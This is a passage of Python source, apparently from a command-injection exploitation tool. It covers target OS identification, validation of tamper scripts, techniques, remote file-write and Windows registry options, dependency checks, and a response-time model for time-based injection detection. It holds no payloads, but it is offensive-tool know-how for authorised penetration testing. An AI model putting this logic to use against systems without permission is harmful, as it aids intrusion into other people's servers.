  identified = settings.OS.WINDOWS if re.search(r"microsoft|win", identified, re.IGNORECASE) else settings.OS.UNIX
  previous = settings.TARGET_OS
  settings.TARGET_OS = identified
  settings.OS_HINTED = False
  settings.IDENTIFIED_TARGET_OS = True
  # Kept for the next run against this target, which then has nothing left to work out here.
  if not menu.options.ignore_session and settings.TARGET_NETLOC:
    from src.utils import session_handler
    session_handler.import_target_os(settings.TARGET_NETLOC, identified)
  if menu.options.os:
    user_os = settings.OS.WINDOWS if menu.options.os.lower() == settings.OS.WINDOWS else settings.OS.UNIX
    if user_os != identified and identified_os():
      settings.TARGET_OS = user_os
  # A document root guessed before the operating system was settled is not one now.
  if settings.TARGET_OS != previous and not settings.USER_APPLIED_WEB_ROOT and not settings.CUSTOM_WEB_ROOT:
    if not web_root_matches_os(settings.WEB_ROOT):
      settings.WEB_ROOT = settings.DEFAULT_WEB_ROOT = ""

"""
What a server banner suggests about the operating system, kept as the order to try things in and
nothing more.

The banner names whatever answers HTTP - a proxy, a CDN, a WAF - and the command runs behind it, so
it is neither relied on to leave a shell out nor remembered for the next run. 'IDENTIFIED_TARGET_OS'
stays unset, which is what keeps the other shell in play until something has run.
"""
def banner_os(named):
  return settings.OS.WINDOWS if re.search(r"microsoft|win", named, re.IGNORECASE) else settings.OS.UNIX

def hint_target_os(named):
  if not named or menu.options.os:
    return
  hinted = banner_os(named)
  previous = settings.TARGET_OS
  settings.TARGET_OS = hinted
  settings.OS_HINTED = True
  # A document root guessed before the operating system was suggested is not one now.
  if settings.TARGET_OS != previous and not settings.USER_APPLIED_WEB_ROOT and not settings.CUSTOM_WEB_ROOT:
    if not web_root_matches_os(settings.WEB_ROOT):
      settings.WEB_ROOT = settings.DEFAULT_WEB_ROOT = ""

"""
Remember the hardware platform the target answered with, so that what was already asked for once
does not have to be asked for again by whatever needs it next.
"""
def set_target_arch(identified):
  if not identified:
    return
  identified = str(identified).strip()
  if not identified:
    return
  settings.TARGET_ARCH = identified
  # Kept for the next run against this target, the way the operating system is.
  if not menu.options.ignore_session and settings.TARGET_NETLOC:
    from src.utils import session_handler
    session_handler.import_target_arch(settings.TARGET_NETLOC, identified)

"""
Decision if the user-defined operating system name,
is different than the one identified by heuristics.
"""
def identified_os():
    # Asked once; every target after that is answered with what was decided then, rather than with
    # nothing - which read as 'keep the identified one' and quietly dropped the user's own '--os'.
    if settings.IGNORE_IDENTIFIED_TARGET_OS is not None:
      return settings.IGNORE_IDENTIFIED_TARGET_OS
    if settings.IGNORE_IDENTIFIED_TARGET_OS == None:
      # Named the way the heuristics name it, so whichever check spotted the difference, the two
      # messages read as the one finding rather than as two operating systems.
      warn_msg = "Identified a different operating system (i.e. '"
      warn_msg += target_os_label() + "') than the one you defined (i.e. '" + menu.options.os.title() + "')."
      settings.print_data_to_stdout(settings.print_bold_warning_msg(warn_msg))
      # Each letter names the operating system it settles on, and the capitalised one is the default.
      message = "How do you want to proceed? [(K)eep the identified '" + target_os_label() + "'"
      message += "/(f)orce the defined '" + menu.options.os.title() + "'/(q)uit] "
      while True:
        proceed_option = (common.read_input(message, default="K", check_batch=True) or "K").strip().lower()
        if proceed_option in ("k", "f", "q"):
          break
        common.invalid_option(proceed_option)
      if proceed_option == "f":
        settings.IGNORE_IDENTIFIED_TARGET_OS = True
        return settings.IGNORE_IDENTIFIED_TARGET_OS
      elif proceed_option == "k":
        settings.IGNORE_IDENTIFIED_TARGET_OS = False
        return settings.IGNORE_IDENTIFIED_TARGET_OS
      elif proceed_option == "q":
        raise SystemExit()

"""
Where each tamper script actually lives, now that they sit under a category directory rather than
all flat in one - built once per run and kept here, since nothing moves a script mid-run.

Keyed by the bare name every caller already uses ('nashornexec', not 'eval.javascript.nashornexec')
so '--tamper=' and everything that reads it back stays exactly as it was before the scripts had
categories at all - only this lookup, and the glob the two callers below used to do directly, needs
to know where a name's file actually is.
"""
_TAMPER_SCRIPT_PATHS = None

def tamper_script_paths():
  global _TAMPER_SCRIPT_PATHS
  if _TAMPER_SCRIPT_PATHS is None:
    _TAMPER_SCRIPT_PATHS = {}
    pattern = os.path.join(settings.TAMPER_SCRIPTS_PATH, "**", "*.py")
    for script in sorted(glob(pattern, recursive=True)):
      name = os.path.basename(script)[:-len(".py")]
      if name == "__init__":
        continue
      _TAMPER_SCRIPT_PATHS[name] = script

  return _TAMPER_SCRIPT_PATHS

"""
The dotted module path a tamper script's bare name imports as, wherever its category placed it.
"""
def tamper_module_path(name):
  script = tamper_script_paths().get(name)
  if not script:
    return "src.tamper." + name
  rel = os.path.relpath(script, settings.TAMPER_SCRIPTS_PATH)[:-len(".py")]
  return "src.tamper." + rel.replace(os.sep, ".")

"""
The tamper scripts the user named, rejected here if any of them names nothing.

Run before the target is touched: an option that cannot be acted on is the user's to correct, and
leaving it until the payloads are built costs a connection test and a WAF probe to find out.
"""
def validate_tamper_scripts():
  # An encoding named the old way is taken as an encoding before it is judged as a script name.
  absorb_encoding_tampers()
  if not menu.options.tamper and not settings.AUTO_TAMPER:
    return []
  # What '--tamper' named, then whatever this run adopted for the parameter in hand - the two are
  # kept in separate places and only ever read together, here.
  raw_scripts = option_list(menu.options.tamper.lower()) if menu.options.tamper else []
  raw_scripts = raw_scripts + list(settings.AUTO_TAMPER)
  provided_scripts = list(dict.fromkeys(script.strip() for script in raw_scripts if script.strip()))
  available_scripts = list(tamper_script_paths().keys())
  for script in provided_scripts:
    if script not in available_scripts:
      err_msg = "The '" + script + "' tamper script does not exist. "
      err_msg += "Use the '--list-tampers' switch for listing available tamper scripts."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
  for first, second in settings.INCOMPATIBLE_TAMPER_SCRIPTS:
    if first in provided_scripts and second in provided_scripts:
      err_msg = "Tamper script '" + first + "' is unlikely to work in combination with the tamper script '" + second + "'."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
  return provided_scripts

"""
Turn '--module' into the switch each named module is read through.

Run before the target is touched, for the same reason the tamper scripts are: a module that does
not exist is the user's to correct, not something to find out a connection test later.
"""
def validate_modules():
  if not menu.options.module:
    return []
  raw_modules = re.split(settings.PARAMETER_SPLITTING_REGEX, menu.options.module.lower())
  provided_modules = list(dict.fromkeys(module.strip() for module in raw_modules if module.strip()))
  for module in provided_modules:
    if module not in settings.MODULES:
      err_msg = "The '" + module + "' module does not exist. Available module"
      err_msg += "s"[len(settings.MODULES) == 1:] + ": "
      err_msg += ", ".join("'" + name + "'" for name in sorted(settings.MODULES)) + "."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    setattr(menu.options, module, True)
  # Kept as the names themselves rather than as what was typed, so whatever asks later whether a
  # module was named does not parse the option a second time.
  settings.USER_APPLIED_MODULE = tuple(provided_modules)
  return provided_modules

"""
Compile what '--test-filter'/'--test-skip' were given, once, before any of it is tested against.

Taken as a pattern where it reads as one, and as the plain text it is where it does not - a filter
of "';" is what somebody wanting that boundary would write, and it is not a regular expression that
compiles. A lone '*' or '+' is read the way it is written in a shell rather than as the repetition
of nothing, which is what it would otherwise be.
"""
def validate_test_selection():
  for option, name in ((menu.options.test_filter, "TEST_FILTER"), (menu.options.test_skip, "TEST_SKIP")):
    if not option:
      continue
    compiled = []
    # Several of them are given the way every other list this tool takes is given, by comma - no
    # boundary has one in it, so nothing is lost by reading it that way.
    for part in (item for item in re.split(settings.PARAMETER_SPLITTING_REGEX, option) if item):
      # Which techniques run is already '--technique' and '--skip-technique', and a name given here
      # would either repeat them or quietly contradict them - said rather than taken either way.
      if re.search(r"[A-Za-z]{2,}", part) and any(part.strip().lower() in known for known in settings.TECHNIQUE_ORDER):
        err_msg = "The option '" + ("--test-filter" if name == "TEST_FILTER" else "--test-skip") + "' selects payload "
        err_msg += "boundaries, and '" + part.strip() + "' names an injection technique. Use '"
        err_msg += ("--technique" if name == "TEST_FILTER" else "--skip-technique") + "' for that."
        settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
        raise SystemExit(settings.EXIT_FAILURE)
      pattern = re.sub(r"([^.])([*+])", r"\g<1>.\g<2>", part.strip("*+"))
      try:
        candidate = re.compile(pattern, re.IGNORECASE)
        # A boundary is made of the characters a pattern is written in - '|' and '||' are separators
        # here before they are alternations, and read as the latter they match every boundary there
        # is rather than the one asked for. Anything that matches nothing at all is meant literally.
        if candidate.search(""):
          raise re.error("matches everything")
      except re.error:
        candidate = re.compile(re.escape(part), re.IGNORECASE)
      compiled.append(candidate)
    setattr(settings, name, compiled or None)

"""
Whether a boundary is one of those this run was told to try.

Only the boundary itself: which techniques run is what '--technique' and '--skip-technique' decide,
and these say what each of the running ones puts on the wire.
"""
def test_selected(whitespace, prefix, suffix, separator):
  if settings.TEST_FILTER is None and settings.TEST_SKIP is None:
    return True
  boundary = prefix + separator + suffix
  # Both the way a boundary is held and the way it can be typed: the separators include a newline
  # and a carriage return, which nobody is going to put on a command line as themselves.
  label = boundary + settings.SINGLE_WHITESPACE + whitespace
  label += settings.SINGLE_WHITESPACE + _urllib.parse.quote(boundary, safe="")
  label += settings.SINGLE_WHITESPACE + _urllib.parse.quote(whitespace, safe="")
  if settings.TEST_FILTER is not None and not any(pattern.search(label) for pattern in settings.TEST_FILTER):
    return False
  if settings.TEST_SKIP is not None and any(pattern.search(label) for pattern in settings.TEST_SKIP):
    return False
  return True

"""
Resolve '--type' into the techniques that show a result that way.

The type is what a finding is reported as, so asking for one is a fair way to ask for the
techniques behind it - and shorter than naming each of them.
"""
def apply_injection_type():
  if not menu.options.type:
    return
  # Asked of the options themselves: this runs before the run has settled which of the two it is on.
  if menu.options.tech or menu.options.skip_tech:
    err_msg = "The options '--type' and '"
    err_msg += "--skip-technique" if menu.options.skip_tech else "--technique"
    err_msg += "' cannot be used simultaneously."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)
  # A string of letters, the way '--technique' is given - a separator between them is allowed too.
  ignored = settings.PARAMETER_SPLITTING_REGEX + settings.SINGLE_WHITESPACE
  letters = ""
  for given in menu.options.type.lower():
    if given in ignored:
      continue
    if given not in settings.AVAILABLE_TYPES:
      err_msg = "You specified wrong value '" + given + "' as injection type. "
      err_msg += "The value for option '--type' must be a string composed by the letters "
      err_msg += ", ".join(settings.AVAILABLE_TYPES).upper()
      err_msg += ". Refer to the official wiki for details."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    letters += settings.AVAILABLE_TYPES[given]
  menu.options.tech = "".join(sorted(set(letters), key=settings.AVAILABLE_TECHNIQUES.index))
  settings.USER_APPLIED_TECHNIQUE = True

"""
The techniques the user named, rejected here on the same ground as the tamper scripts above.
"""
def validate_techniques():
  if not menu.options.tech:
    return
  letters = menu.options.tech.lower()
  for legacy, current in settings.LEGACY_TECHNIQUE_LETTERS.items():
    letters = letters.replace(legacy, current)
  selectable = list(settings.AVAILABLE_TECHNIQUES)
  # The code injection sink was named here before '--eval' existed, and main.py still reads it from here.
  if not settings.SKIP_TECHNIQUES:
    selectable.append(settings.EVAL_TECHNIQUE_LETTER)
  ignored = settings.PARAMETER_SPLITTING_REGEX + settings.SINGLE_WHITESPACE
  unknown = [letter for letter in letters if letter not in selectable and letter not in ignored]
  if unknown:
    err_msg = "You specified wrong value '" + unknown[0] + "' as injection technique. "
    err_msg += "The value for option '"
    err_msg += "--skip-technique" if settings.SKIP_TECHNIQUES else "--technique"
    err_msg += "' must be a string composed by the letters "
    err_msg += ", ".join(settings.AVAILABLE_TECHNIQUES).upper()
    err_msg += ". Refer to the official wiki for details."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

"""
The remaining options whose value can be judged on its own, on the same ground as the two above.
"""
def validate_options():
  if menu.options.level not in (None, False):
    try:
      level = int(menu.options.level)
    except (TypeError, ValueError):
      level = None
    if level not in (settings.DEFAULT_INJECTION_LEVEL, settings.COOKIE_INJECTION_LEVEL, settings.HTTP_HEADER_INJECTION_LEVEL):
      err_msg = "The value for option '--level' must be an integer value from range [1, 3]."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.eval_sink:
    # 'py' and 'python' name the same language, here as for '--interpreter'.
    if settings.resolve_language(menu.options.eval_sink) not in (settings.EVAL_ALL_LANGUAGES,) + settings.SUPPORTED_EVAL_LANGUAGES:
      err_msg = "You defined an invalid language '" + menu.options.eval_sink + "' for '--eval'. "
      err_msg += "Supported languages are: " + ", ".join(settings.SUPPORTED_EVAL_LANGUAGES) + "."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.file_write is not None and not menu.options.file_dest:
    err_msg = "You must specify the host's absolute filepath to write (i.e. '--file-dest')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.file_dest and menu.options.file_write is None:
    err_msg = "You must enter the '--file-write' parameter."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  # The remote destination must be an absolute filepath (Unix-style, Windows drive-letter, or UNC).
  if menu.options.file_dest and not (menu.options.file_dest.startswith(("/", "\\")) or \
     re.match(r"^[A-Za-z]:[\\/]", menu.options.file_dest)):
    err_msg = "The value for option '--file-dest' must be an absolute filepath "
    err_msg += "(e.g. '/tmp/file' or 'C:\\Windows\\Temp\\file')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.file_write is not None and not os.path.exists(menu.options.file_write):
    err_msg = "The specified local file '" + menu.options.file_write + "' does not exist."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  reg_actions = (menu.options.reg_read, menu.options.reg_add, menu.options.reg_del)
  if sum(bool(_) for _ in reg_actions) > 1:
    err_msg = "The options '--reg-read', '--reg-add' and '--reg-del' cannot be used simultaneously."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if any(reg_actions) and not menu.options.reg_key:
    err_msg = "You must specify the Windows registry key to use (i.e. '--reg-key')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.reg_key and not any(reg_actions):
    err_msg = "The option '--reg-key' requires one of '--reg-read', '--reg-add' or '--reg-del'."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.reg_read and not menu.options.reg_value:
    err_msg = "You must specify the registry value to read (i.e. '--reg-value')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.reg_add and not menu.options.reg_value:
    err_msg = "You must specify the registry value to write (i.e. '--reg-value')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.reg_add and menu.options.reg_data is None:
    err_msg = "You must specify the registry value's data to write (i.e. '--reg-data')."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if menu.options.reg_data is not None and not menu.options.reg_add:
    err_msg = "The option '--reg-data' requires '--reg-add'."
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  if any(reg_actions):
    if menu.options.reg_type.upper() not in settings.REG_VALUE_TYPES:
      err_msg = "The value for option '--reg-type' must be one of: "
      err_msg += ", ".join(settings.REG_VALUE_TYPES) + "."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
    menu.options.reg_type = menu.options.reg_type.upper()

"""
Checking for all required third-party library dependencies.
"""
def third_party_dependencies():
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Checking for all required third-party library dependencies."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))

  try:
    __import__("sqlite3")
  except ImportError:
    err_msg = settings.APPLICATION + " requires 'sqlite3' third-party library "
    err_msg += "to store previous injection points and commands. "
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

  try:
    __import__("readline")
  except (ImportError, AttributeError):
    if settings.IS_WINDOWS:
      try:
        __import__("pyreadline")
      except ImportError:
        err_msg = "TAB completion and history support features require "
        err_msg += "the 'pyreadline' (third-party) library."
        settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    elif settings.PLATFORM == "posix":
      try:
        __import__("gnureadline")
      except ImportError:
        err_msg = "TAB completion and history support features require "
        err_msg += "the 'gnureadline' (third-party) library."
        settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    pass

"""
True when the given module can be imported on this host, without importing it.
"""
def _dependency_available(name):
  import importlib.util
  try:
    return importlib.util.find_spec(name) is not None
  except (ImportError, AttributeError, ValueError):
    return False

"""
Lists the third-party dependencies, saying which of them this host already has.
"""
def list_dependencies():
  import shutil

  info_msg = "Checking for third-party dependencies."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  # Named after whichever one is providing it, or after the one to install where none is.
  readline_module = ("gnureadline", "pyreadline")[settings.IS_WINDOWS]
  for module in ("readline", readline_module):
    if _dependency_available(module):
      readline_module = module
      break

  rows = [
    ("sqlite3", _dependency_available("sqlite3"),
     "Storing the injection points and commands of previous runs."),
    (readline_module, _dependency_available(readline_module),
     "TAB completion and command history in the shells."),
    ("yaml", _dependency_available("yaml"),
     "Reading an OpenAPI description written in YAML ('--openapi')."),
    ("git", shutil.which("git") is not None,
     "Updating to the latest revision ('--update')."),
    # Read here rather than from settings, which is not given '--msf-path' until later on.
    ("metasploit-framework", os.path.exists(menu.options.msf_path or settings.METASPLOIT_PATH),
     "Handing a session over to Metasploit ('--msf-path')."),
  ]

  menu.print_dependency_table("Third-party dependencies", rows)

  missing = [name for name, installed, _ in rows if not installed]
  if not missing:
    info_msg = "Every third-party dependency is installed."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  else:
    # Said as a warning rather than an error: all but 'sqlite3' are optional, and each one that is
    # absent costs only the option named beside it.
    warn_msg = "Missing third-party dependenc" + ("ies", "y")[len(missing) == 1] + ": "
    warn_msg += ", ".join("'" + name + "'" for name in missing) + "."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

"""
Print the authentiation error message.
"""
def http_auth_err_msg():
  err_msg = "Use the '--auth-cred' option to provide a valid pair of "
  err_msg += "HTTP authentication credentials (e.g. '--auth-cred=admin:admin'), "
  err_msg += "or use the '--ignore-code=401' option to ignore HTTP error 401 (Unauthorized) "
  err_msg += "and continue tests without providing valid credentials."
  settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
  raise SystemExit(settings.EXIT_FAILURE)

"""
Error while accessing session file
"""
def error_loading_session_file():
  err_msg = "An error occurred while accessing session file ('"
  err_msg += settings.SESSION_FILE + "'). "
  err_msg += "Use the '--flush-session' switch."
  settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
  raise SystemExit(settings.EXIT_FAILURE)

"""
EOFError
"""
def EOFError_err_msg():
  if settings.STDIN_PARSING:
    settings.print_data_to_stdout(settings.SINGLE_WHITESPACE)
  err_msg = "Exiting, due to EOFError."
  settings.print_data_to_stdout(settings.print_error_msg(err_msg))

"""
Ask whether to ignore an already-completed action's stored session and redo it.
"""
def ask_redo_stored_session(verb, redo_action):
  while True:
    message = "Do you want to ignore stored session and " + verb + " again? [y/N] "
    again = common.read_input(message, default="N", check_batch=True)
    if again in settings.CHOICE_YES:
      """
      Ignored for this one action, then put back. The answer was about redoing what was just asked
      about, not about the rest of the run - left set, every stored result after it is re-fetched
      from the target, including the ones a later prompt of its own would have offered to keep.
      """
      stored_choice = menu.options.ignore_session
      menu.options.ignore_session = True
      try:
        redo_action()
      finally:
        menu.options.ignore_session = stored_choice
      return
    elif again in settings.CHOICE_NO:
      return
    elif again in settings.CHOICE_QUIT:
      raise SystemExit()
    else:
      common.invalid_option(again)

"""
Message regarding unexpected time delays due to unstable requests
"""
def time_delay_due_to_unstable_request(timesec):
  if settings.UNSTABLE_REQUEST_CHOICE:
    if settings.UNSTABLE_REQUEST_CHOICE == "c" and settings.UNSTABLE_REQUEST_BUMPS < settings.MAX_UNSTABLE_TIMESEC_BUMP:
      timesec = timesec + 1
      settings.UNSTABLE_REQUEST_BUMPS = settings.UNSTABLE_REQUEST_BUMPS + 1
    return timesec, settings.UNSTABLE_REQUEST_CHOICE == "c"

  # Built once: appended to inside the loop, every answer that was not one of the options asked the
  # question again on the end of the one before it.
  message = "Unexpected time delays have been identified."
  message += " How do you want to proceed? [(C)ontinue with a longer delay/(s)kip this candidate and try the next] "
  settings.print_data_to_stdout(settings.END_LINE.CR)
  while True:
    proceed_option = common.read_input(message, default="C", check_batch=True)
    if proceed_option.lower() in settings.CHOICE_PROCEED :
      if proceed_option.lower() == "c":
        settings.UNSTABLE_REQUEST_CHOICE = "c"
        settings.UNSTABLE_REQUEST_BUMPS = 1
        timesec = timesec + 1
        false_positive_fixation = True
        return timesec, false_positive_fixation
      elif proceed_option.lower() == "s":
        settings.UNSTABLE_REQUEST_CHOICE = "s"
        false_positive_fixation = False
        return timesec, false_positive_fixation
      elif proceed_option.lower() == "q":
        raise SystemExit()
    else:
      common.invalid_option(proceed_option)
      pass

"""
True only for a genuinely finished stored value - a partial (interrupted-run) marker isn't a result yet, and must be treated the same as "nothing stored" so the caller re-runs (and thereby resumes) it instead of handing back the raw marker.
"""
def usable_stored_cmd(stored_value):
  return bool(stored_value) and not stored_value.startswith(settings.PARTIAL_VALUE_MARKER)

"""
Whether the target's own answers move about enough to hide a delay inside their spread.

Read as how far the times are spread rather than as how long they are: a target that always takes
the same three seconds answers a delay as plainly as a fast one does, and asking about it only
because it is slow refuses a technique that would have worked. It is the swing between answers
that a delay has to stand clear of, so that is what is measured.
"""
def response_times_unsteady():
  sample = strip_time_outliers(settings.RESPONSE_TIMES)
  if not sample or len(sample) < 2:
    return False
  """
  Read against the target's own pace as well as in seconds of its own.

  Half a second of movement is the whole answer on a page that comes back at once, and a sixth of
  one on a sink that runs a command first - so a fixed bar in seconds is cleared by a slow target
  on nothing but its latency, which is the one reading this question exists to avoid. Both have to
  hold: a spread too small to matter is not lagging whatever share of the answer it is.
  """
  deviation = statistics.stdev(sample)
  return (deviation > settings.SLOW_TARGET_RESPONSE_STDEV
          and deviation > statistics.mean(sample) * settings.WARN_TIME_RELATIVE_STDEV)

"""
Drop high-latency spikes from a response-time sample via a median/MAD cutoff.
"""
def strip_time_outliers(values):
  if not values or len(values) < settings.MIN_OUTLIER_SAMPLE:
    return values
  ordered = sorted(values)
  median = ordered[len(ordered) // 2]
  mad = sorted(abs(value - median) for value in values)[len(values) // 2]
  if mad > 0:
    cutoff = median + settings.TIME_OUTLIER_MAD_COEFF * 1.4826 * mad
  elif median > 0:
    # A deviation of zero is what a steady target looks like, not a reason to keep a spike: with
    # most samples identical the median is the target's own speed, and a multiple of it is the
    # cutoff. This is the shape a small probe model usually has.
    cutoff = median * (1 + settings.TIME_OUTLIER_MAD_COEFF)
  else:
    return values
  result = [value for value in values if value <= cutoff]
  # Half the sample has to survive, and at least the two a deviation can be taken from. Holding out
  # for the full minimum instead would mean a sample of exactly that size could never lose anything.
  return result if len(result) >= max(2, len(values) // 2) else values

"""
Feed a genuinely non-delayed response time into the rolling baseline model.
"""
def record_probe_response_time(exec_time):
  # 'None' is a request given up on without an answer ('--ignore-timeouts') - nothing to learn the target's pace from.
  if exec_time is None:
    return
  """
  Only where the request it timed actually reached the sink.

  A probe is a plain request with the payload's own work added on top, so it cannot come back
  faster than a plain one does. One that does was answered by something in front of the sink - a
  filter rejecting the payload outright returns at once, having run no command at all - and it says
  what that refusal costs, not what a probe costs. Taken into the model, those pull the mean toward
  nothing and the threshold down onto its floor, so an ordinary answer reads as a delay: the delay
  asked for is raised against a target that was answering normally, and every probe after it pays
  the longer wait for nothing.
  """
  plain = strip_time_outliers(settings.RESPONSE_TIMES)
  if len(plain) >= 2 and exec_time < statistics.mean(plain) * settings.MIN_PROBE_RELATIVE_COST:
    return
  settings.PROBE_RESPONSE_TIMES.append(exec_time)
  if len(settings.PROBE_RESPONSE_TIMES) > settings.MAX_TIME_RESPONSES:
    settings.PROBE_RESPONSE_TIMES[:] = settings.PROBE_RESPONSE_TIMES[-(settings.MAX_TIME_RESPONSES // 2):]

"""
Record a plain request's response time
"""
def record_baseline_response_time(exec_time):
  if exec_time is None:
    return
  settings.RESPONSE_TIMES.append(exec_time)
  if len(settings.RESPONSE_TIMES) > settings.MAX_TIME_RESPONSES:
    settings.RESPONSE_TIMES[:] = settings.RESPONSE_TIMES[-(settings.MAX_TIME_RESPONSES // 2):]

"""
Blocking warm-up: fills the response-time model to MIN_TIME_RESPONSES before the first real timing
comparison, instead of running that decision on a thin or empty model.

Says whether it announced itself, so a caller that goes on to fill a second model can carry on
under the one line rather than printing the same warning over the top of it. Such a caller passes
'close' as False and closes the line itself once its own dots are done.
"""
def warm_up_response_baseline(url, http_request_method, close=True):
  # Nothing reads the model once '--disable-stats' is given, so the requests that fill it are not
  # spent either.
  if menu.options.disable_stats:
    return False
  if len(settings.RESPONSE_TIMES) >= settings.MIN_TIME_RESPONSES:
    return False
  warn_msg = settings.TIMING_BASELINE_MSG
  warn_msg += "." if settings.VERBOSITY_LEVEL != 0 else ", please wait..."
  # The open line says what is being tested, so it is closed rather than written over - and this
  # one is left open in its turn, for the dots below to be counted off on it.
  settings.close_progress_line()
  settings.print_data_to_stdout(settings.END_LINE.CR + settings.print_warning_msg(warn_msg))
  # A target that has stopped answering returns nothing to record, and the model would never fill:
  # every sample is given a turn, and the ones that failed are not asked for again forever.
  attempts = 0
  max_attempts = settings.MIN_TIME_RESPONSES * 2
  while len(settings.RESPONSE_TIMES) < settings.MIN_TIME_RESPONSES and attempts < max_attempts:
    attempts += 1
    sample = requests.quick_response_time_sample(url, http_request_method)
    if sample is not None:
      record_baseline_response_time(sample)
    if settings.VERBOSITY_LEVEL == 0:
      settings.print_data_to_stdout(".")
  if close and settings.VERBOSITY_LEVEL == 0:
    settings.print_data_to_stdout(" (done)")
  if len(settings.RESPONSE_TIMES) < settings.MIN_TIME_RESPONSES:
    # Nothing came back at all, so there is no baseline to read a delay against - and a technique
    # that measures against an empty model would call every answer whatever it started out expecting.
    if not settings.RESPONSE_TIMES:
      settings.close_progress_line()
      return target_unusable("The target answered none of the " + str(settings.MIN_TIME_RESPONSES) +
                             " requests the response-time model asks for, so a time-related result "
                             "would have nothing to be read against.")
    warn_msg = "The target answered " + str(len(settings.RESPONSE_TIMES)) + " of the "
    warn_msg += str(settings.MIN_TIME_RESPONSES) + " requests the response-time model asks for. "
    warn_msg += "Time-related results are read against what was collected."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    settings.close_progress_line()
  check_lagging()
  return True

"""
Warns once (whichever call site reaches it first) if the connection is already too jittery to trust automatically, and disables timesec auto-shrinking for the rest of the run. Returns True if lagging is (or was already found to be) detected.
"""
def check_lagging():
  # Settled once, but not off whatever two samples happened to be in hand: a spread read that early
  # says more about the pair than about the connection, so the verdict waits for a model to read.
  if not settings.LAGGING_CHECKED and len(settings.RESPONSE_TIMES) >= settings.MIN_TIME_RESPONSES // 2:
    settings.LAGGING_CHECKED = True
    deviation = statistics.stdev(settings.RESPONSE_TIMES)
    pace = statistics.mean(settings.RESPONSE_TIMES)
    """
    Read against the target's own pace as well as in seconds of its own.

    Half a second of movement is the whole answer on a page that comes back at once, and ordinary
    jitter on one that runs a command before answering - a sink that pings for three seconds clears
    a fixed half-second bar on nothing more than being itself. Called laggy on that alone, the run
    raises the delay it asks for and every probe after it pays the longer wait, which is hours of
    waiting bought against a target that was steady all along.
    """
    if deviation > settings.WARN_TIME_STDEV and deviation > pace * settings.WARN_TIME_RELATIVE_STDEV:
      said = settings.LAGGING_DETECTED
      settings.LAGGING_DETECTED = settings.JITTER_SEEN = settings.ADJUST_TIME_DELAY_DISABLED = True
      # Said once, however many times the model is taken again.
      if not said:
        warn_msg = "Detected considerable lagging in the connection response(s). "
        warn_msg += "Consider using a higher '--time-sec' value (e.g. '10' or more)."
        settings.print_data_to_stdout(settings.print_critical_msg(warn_msg))
  return settings.LAGGING_DETECTED

"""
Current adaptive delay threshold (mean + N*stdev of the baseline), or None if there's no data to compute a deviation from yet.
"""
def _delay_threshold_from(times, timesec=None):
  sample = strip_time_outliers(times)
  if len(sample) < 2:
    return None
  # Taken over one fewer than the sample holds, the way the reference for this takes it: what is in
  # hand is a sample of the target's answers rather than all of them, and dividing by the count
  # understates how far the rest of them spread. The coefficient this is multiplied by was chosen
  # for that estimator, so taking it the other way quietly narrows the margin it stands for - a
  # tenth of it on the five answers a probe model starts from, which is the model a delay asked for
  # is read against.
  deviation = statistics.stdev(sample)
  mean = statistics.mean(sample)
  """
  A sample that does not vary is a steady target, not an unusable one. Answering "no threshold"
  there hands the decision to the model of plain requests, which are cheaper than these probes -
  so an ordinary probe reads as delayed, and the check that proves a finding real by asking
  something that cannot be true sees a delay and calls the finding a false positive. The relative
  margin below covers the case on its own.
  """
  relative = mean * settings.MIN_RELATIVE_DELAY_MARGIN
  """
  A margin read off the target's own pace keeps climbing with it, while the delay being asked for
  stays where it was put - so past a slow enough target the bar stands higher than any answer the
  payload can produce, and a delay that fires every time is never once seen. Half the delay asked
